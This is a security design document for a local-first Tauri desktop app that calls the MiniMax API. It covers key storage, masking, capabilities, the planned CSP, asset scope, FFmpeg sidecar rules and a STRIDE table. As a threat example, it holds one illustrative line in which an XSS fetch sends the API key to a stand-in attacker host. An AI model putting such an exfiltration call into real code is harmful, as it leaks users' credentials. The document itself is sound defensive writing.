# 15 — Security

> The API key never crosses into the webview; all sensitive I/O happens in the
> Rust backend. Lumio is local-first: no telemetry, no remote project sync. The
> key lives in a local TOML file restricted to owner-only permissions.

This document grounds every claim in the code under `src-tauri/`, the
shipped `tauri.conf.json` / `capabilities/default.json`, and `.gitignore`.
**Implemented** controls are described in present tense. Controls marked
*planned* are designed but not yet wired.

## 1. API-key handling

The MiniMax API key is the only long-lived secret Lumio holds. The strategy
is **never let the webview see it**: any code reachable from the renderer
(XSS, a compromised npm dep, a malicious rich-text paste handler) is
treated as partially hostile.

### Storage: local TOML file (`$APPDATA/lumio/secrets.toml`)

The key is persisted in a plain TOML file at the app data root:

```toml
[minimax]
api_key = "sk-..."
```

Earlier revisions stored the key in the OS keychain via the `keyring`
crate. That was dropped: on macOS unsigned `tauri dev` rebuilds,
`keyring` 3.x opened an *ephemeral* keychain whose entries vanished on
restart, so "the key disappears after relaunch" became the default dev
experience. A local file is predictable, easy to back up, and portable
across machines.

`src-tauri/src/state.rs` defines the load / set / clear flows. The path
is resolved once in `lib.rs`'s `.setup(|app| …)` hook
(`app.path().app_data_dir().join("lumio").join("secrets.toml")`) and
passed into `AppState::new(config_path)`:

- **Load at startup** — `AppState::new` (state.rs) reads the file and
  deserializes it. A missing file or missing `[minimax].api_key` yields
  `None`, never an error — first-run users see the "no key" prompt, not a
  crash. A corrupt file is logged loud so it is distinguishable from
  "never configured".
- **Set** — `set_key` serializes the full file and writes it *first*
  (atomic: stage to `secrets.toml.tmp`, then rename), then mirrors into
  the in-memory `RwLock`. If the file write fails, the in-memory copy is
  never updated, so the two cannot diverge.
- **Permissions** — every write sets the file to **`0600` (owner-only)
  on Unix**; on Windows it inherits the user-private ACL under
  `%APPDATA%`. This mitigates the fact that the key is plaintext on disk
  (the keychain encrypted it at rest) — a deliberate trade for the
  reliability the keychain could not provide in dev.
- **Clear** — `clear_key` rewrites the file with the key removed
  (best-effort) and sets the in-memory copy to `None` unconditionally.
  A failed rewrite must not block the user's intent to "forget this key".
- **Read for a request** — `require_key` (state.rs) returns
  `MiniMaxError::NoApiKey` if unset, so every command surfaces the same
  "configure your API key" UX without bespoke guarding.

### Memory: `Arc<RwLock<Option<String>>>`

The in-memory copy is `Arc<RwLock<Option<String>>>` (state.rs:20). Read
locks are taken by every concurrent `#[tauri::command]`; write locks are
held briefly inside `set_key` / `clear_key` and **never across `.await`**.
The only failure mode is lock poisoning, mapped to
`MiniMaxError::Other("lock poisoned")`. The key type is `String` (not
`SecretString`) — a known tradeoff; the renderer never receives it, and
no log path formats it.

### Masked prefix only — never plaintext to the webview

`AppState::status()` (state.rs:51–58) returns
`(has_key: bool, masked: Option<String>)`; the Tauri commands wrap that
into `ApiKeyStatus { has_key, masked }` (`commands.rs:18–21`). The
`mask_key` helper (state.rs:89–97) emits `sk-…3f2a`:

- first 3 chars + `…` + last 4 chars for any key longer than 8;
- `••••` for anything shorter, so partial pastes aren't echoed back.

The settings page (`src/routes/settings.tsx`) is the only consumer and
uses `masked` as a visual confirmation. There is no command that returns
the plaintext key — `generate_handler!` in `lib.rs:35–47` lists no
`minimax_get_api_key`.

```mermaid
flowchart LR
  U[User pastes key] -->|invoke minimax_set_api_key| S[Rust command]
  S -->|atomic write 0600| F[(secrets.toml)]
  S -->|RwLock::write| M[In-memory copy]
  S -->|mask_key| UI[masked sk-…3f2a]
  UI -->|invoke minimax_api_key_status| Web[Webview]
  M -->|require_key| N[Outgoing reqwest/TLS call]
  N -->|Authorization: Bearer…| API[(api.minimax.io)]
```

The plaintext exists in (a) `secrets.toml` on disk (0600, owner-only),
(b) the in-memory `RwLock` inside the Rust process, and (c) the
`Authorization: Bearer …` header on outbound HTTPS — never in the
webview, never in a log. Disk storage is a deliberate trade of the
keychain's encrypted-at-rest guarantee for restart reliability; the
0600 permission (§1 "Permissions") is the mitigation.

## 2. Integration-boundary security rationale

Full architectural rationale in
[02 — Integration Boundary](02-integration-boundary.md). Security
implications of that decision:

- **No key in the renderer → not exfiltrable by XSS or a compromised
  dependency.** A webview's memory is reachable from devtools and from any
  script running in the main world. Putting the key in JS means a single
  XSS could `fetch("https://evil.tld/?k=" + key)` in one frame.
- **No CORS hacks.** MiniMax does not return broad
  `Access-Control-Allow-Origin` headers. A direct `fetch` with an
  `Authorization` header is a pre-flighted cross-origin request the
  browser blocks. `reqwest` in Rust has no CORS layer; it just works.
- **WebSocket auth must be set by Rust.** The synchronous TTS path
  authenticates with `Authorization: Bearer …` on
  `wss://api.minimax.io/ws/v1/t2a_v2`. The browser `WebSocket` constructor
  accepts only a URL and subprotocols — it cannot attach custom headers.
  Subprotocol trickery (passing the key in the URL query) is rejected
  because it leaks the key into URLs and logs.

The webview only ever issues `invoke("minimax_*", …)` and listens for
Tauri events.

## 3. Tauri capability / permission surface

`src-tauri/capabilities/default.json` declares the **exact** set of
plugin permissions attached to the `main` window:

```json
{
  "identifier": "default",
  "windows": ["main"],
  "permissions": [
    "core:default",
    "core:event:default",
    "core:window:default",
    "shell:allow-open",
    "store:default",
    "dialog:default",
    "fs:default"
  ]
}
```

| Permission            | Granted surface                                                | Deliberately excluded                                                                                                                |
| --------------------- | -------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| `core:default`        | Path, event, window, webview, app, image, resources, menu, tray | —                                                                                                                                    |
| `core:event:default`  | `emit` / `listen` / `once` for Tauri events                    | —                                                                                                                                     |
| `core:window:default` | Standard window operations (resize, focus, close)              | No permission to spawn extra windows.                                                                                                  |
| `shell:allow-open`    | `open` `http(s)://`, `tel:`, `mailto:` URLs                    | **No** `shell:allow-execute` and **no** `shell:allow-spawn` — JS cannot run arbitrary processes. The FFmpeg sidecar runs as a Rust subprocess, not a JS shell call. |
| `store:default`       | `tauri-plugin-store` (theme, language)                         | —                                                                                                                                     |
| `dialog:default`      | Native open / save / message dialogs                           | No multi-file or remote dialogs.                                                                                                       |
| `fs:default`          | Tauri 2 default FS scope                                       | Anything outside `assetProtocol.scope` (§5) cannot be reached from the webview.                                                       |

**Least-privilege intent:** this list is the *minimum* needed for the
current features. The sidecar permission (`shell:allow-execute` with a
fixed `name: "ffmpeg"`) is **not** granted today and will be added as a
dedicated, scope-restricted entry when the FFmpeg sidecar lands. See §6.

## 4. Content security

### MiniMax content-policy error codes (1026 / 1027)

The MiniMax API rejects prompts and outputs that trip its content policy
with `base_resp.status_code` values of `1026` (input sensitive) and
`1027` (output sensitive). Lumio's transport is:

1. `reqwest` returns the response.
2. `BaseResp::ok_or_error()` in `src-tauri/src/minimax/types.rs:15–27`
   converts any non-zero `status_code` into
   `MiniMaxError::Api { code, message }`. There is **no special-case for
   1026 / 1027 in Rust** — the error is structured, not stringified, and
   carries both the numeric code and the human message.
3. `MiniMaxError` derives `Serialize` (`error.rs:7–8`), so the webview
   receives `{ kind: "api", code: 1026, message: "…" }` intact.
4. The UI is expected to map these codes to **actionable** messages per
   the guidance in
   [03 — API Reference §Error codes](03-minimax-api-reference.md#error-codes):
   - `1026` (input sensitive) → "Your prompt was rejected. Revise the
     wording and try again." with a link back to the editor.
   - `1027` (output sensitive) → "The generated output was filtered.
     Tap regenerate to try a different take." with a button that
     re-issues the same `prompt` / `seed`.

This split — code in Rust, UX in TypeScript — means new codes can be
added to the reference table without a binary rebuild, while the
transport stays type-safe.

### Content-Security Policy — *planned*

`src-tauri/tauri.conf.json` ships `"csp": null` in `app.security.csp`
today. That is a deliberate dev-time choice (HMR + Vite + `tauri://`
interop) but is not the long-term posture.

**Planned tightening:**

```jsonc
"security": {
  "csp": {
    "default-src":     "'self'",
    "connect-src":     ["'self'", "ipc:", "tauri:", "asset:"],
    "img-src":         ["'self'", "asset:", "data:"],
    "media-src":       ["'self'", "asset:", "blob:"],
    "style-src":       ["'self'", "'unsafe-inline'"],
    "script-src":      ["'self'"],
    "font-src":        ["'self'", "data:"],
    "object-src":      ["'none'"],
    "frame-ancestors": ["'none'"],
    "base-uri":        ["'self'"]
  }
}
```

- **No `connect-src` to third-party hosts.** Lumio's only outbound
  targets (`api.minimax.io`, `api.minimaxi.com`) are reached by Rust,
  not the webview — the browser CSP does not need to allow them.
- **No inline scripts / no eval.** Tailwind v4 and shadcn/Radix do not
  require `unsafe-inline` for `script-src`; only `style-src` keeps it
  (component libraries inject style attributes).
- **No remote frame ancestors.** The Lumio window is not meant to be
  embedded.
- The dev server (`http://localhost:5180`) is added to `connect-src`
  only in dev builds; release CSP drops it.

## 5. Asset protocol scope

Generated media is stored under
`$APPDATA/lumio/<project>/assets/…` (doc 02 §Asset resolution). The
webview previews those files through Tauri's `asset:` protocol, which
is explicitly scoped in `tauri.conf.json`:

```jsonc
"assetProtocol": {
  "enable": true,
  "scope": ["$APPDATA/**", "$APPCACHE/**", "$RESOURCE/**"]
}
```

- **`$APPDATA/**`** — user-mutable app data: cached generations, project
  assets, the settings store file.
- **`$APPCACHE/**`** — Tauri-managed cache (primarily the webview's
  HTTP cache).
- **`$RESOURCE/**`** — read-only bundled resources (icons, the sidecar
  directory).
- **No `$HOME`, `$DOCUMENT`, `$DOWNLOAD`.** A path outside these three
  roots cannot be loaded into the webview, even if a script builds an
  `asset://` URL for it. The asset scope is the file-system analog of
  the capability list: closed by default.

## 6. FFmpeg sidecar safety — *planned*

The final-render path (Phase 8 in
[05 — Movie Pipeline](05-movie-pipeline.md)) needs to run FFmpeg. The
FFmpeg sidecar is **not** wired up today; doc 02 line 72 lists it as
planned. This section is the contract the implementation must satisfy:

- **Process spawn owned by Rust.** The render command runs from
  `src-tauri/src/commands.rs` and invokes FFmpeg as a child process via
  `std::process::Command` / `tokio::process::Command`. The webview
  receives only progress events and the final output path.
- **Bounded argv, no shell interpolation.** Filtergraphs and per-clip
  arguments are passed as `Command::arg(...)` so each token is
  delivered literally — no `sh -c` / `cmd /C`, no string
  concatenation, no env expansion. A clip file with a space or quote
  in its name is safe.
- **Validated local asset paths only.** Every `-i <input>` argument
  resolves via the canonicalisation used in §5 — the path must live
  under `$APPDATA/lumio/<project>/assets/`. Paths that escape that
  root (`../`, absolute `$HOME`, symlinks pointing outside) are
  rejected before the spawn.
- **Capability entry added at implementation time.** A scoped
  `shell:allow-execute` with `sidecar: true` and a fixed
  `name: "ffmpeg"` is added to `capabilities/default.json`. JS does
  **not** gain a general `execute` permission; the sidecar is invoked
  from Rust only.
- **No network from FFmpeg.** FFmpeg is invoked with
  `-protocol_whitelist file,pipe` so it cannot fetch from `http(s)://`
  even if a malicious filtergraph tried to load a remote source.

## 7. Local-first posture

- **No telemetry.** The Rust binary loads no analytics SDK; the
  frontend calls no third-party tracking endpoint. `tracing_subscriber`
  defaults to `lumio=info,tauri=info` (`src-tauri/src/lib.rs:21–25`)
  and writes to stderr only. **No `reqwest` tracing / inspect
  middleware is installed** (no `reqwest_tracing`, no
  `reqwest-middleware`, no custom `header_sensitive` layer), so
  request headers — including `Authorization` — are never emitted to
  the log stream in the first place.
- **No remote project sync.** A project lives at
  `$APPDATA/lumio/<project>/` and never leaves the machine unless the
  user explicitly exports a render. No cloud-save, no account, no
  per-user identifier sent to any backend.
- **The API key IS on disk, but locked down.** The key lives in
  `$APPDATA/lumio/secrets.toml` with `0600` permissions (§1) — the one
  credential-bearing file Lumio writes. Everything else under `$APPDATA`
  (generated media assets, the project JSON, the `tauri-plugin-store`
  settings KV) is credential-free. The asset-scope `$APPDATA/**` exists
  so the webview can preview generated media; `secrets.toml` is never
  loaded through the `asset:` protocol, and no command exposes its path
  or contents to the renderer.
- **No `Origin` trust is given to the webview.** Every privileged
  action — generating media, polling tasks, reading the key — goes
  through an explicit `#[tauri::command]` with typed arguments. There
  is no `postMessage` listener and no `window.__TAURI_INTERNALS__`
  abuse surface beyond the documented IPC.

## 8. `.gitignore` guards

```gitignore
# Environment & secrets — NEVER commit API keys
.env
.env.*
!.env.example
```

- `.env` and every dotenv variant are ignored.
- `.env.example` is the *one* allowed dotenv file; it contains only
  non-sensitive overrides (the MiniMax host, the `RUST_LOG` filter)
  and explicitly states that **the API key is not an env var** —
  it is entered in-app and stored in a local TOML file
  (`$APPDATA/lumio/secrets.toml`; `.env.example:15`).
- Tauri build outputs (`src-tauri/target/`, `src-tauri/gen/`) are
  ignored, so compiled binaries never land in git.

## 9. Threat / defense table (STRIDE-lite)

| STRIDE | Threat                                                       | Defense in Lumio                                                                                                                       |
| ------ | ------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------- |
| **S**poofing | A malicious script impersonates a Tauri command       | Tauri IPC validates the invoke origin; commands are registered explicitly in `generate_handler!` (lib.rs:35–47).                       |
| **T**ampering | A compromised npm dep tampers with the screenplay editor | The key is in Rust, not in JS. A renderer-side tamper cannot reach the Authorization header, `secrets.toml`, or the in-memory copy.                                              |
| **R**epudiation | User denies running a generation that consumed quota | Lumio is single-user and local — non-repudiation is not a design goal. The system of record for quota usage is MiniMax's server-side accounting, not the client. [Planned] a per-project event log for user-facing history. |
| **I**nformation disclosure | API key leaks via logs, screenshots, or local files | Plaintext key in `secrets.toml` (0600 owner-only) + Rust memory. Webview receives only `sk-…3f2a`. No reqwest tracing logs headers. `.gitignore` blocks `.env*`. |
| **D**oS | A bug in the webview spawns infinite invocations             | Each `#[tauri::command]` is async on tokio; the token badge is a read-only call. Closing the window cancels in-flight futures.         |
| **E**oP | JS gains shell / FS access beyond the capability allows     | `capabilities/default.json` is a closed list. `shell:allow-execute` is not granted; FS reach is bounded to `$APPDATA/$APPCACHE/$RESOURCE` (§5). |

## See also

- [02 — Integration Boundary](02-integration-boundary.md) — the architectural decision that makes the rest of this document possible.
- [03 — API Reference](03-minimax-api-reference.md) — full error-code table, including 1026 / 1027 content-policy codes.
- [04 — Data Model](04-data-model.md) — where the project, characters, and timeline live on disk.
- [05 — Movie Pipeline](05-movie-pipeline.md) — the render / sidecar context.
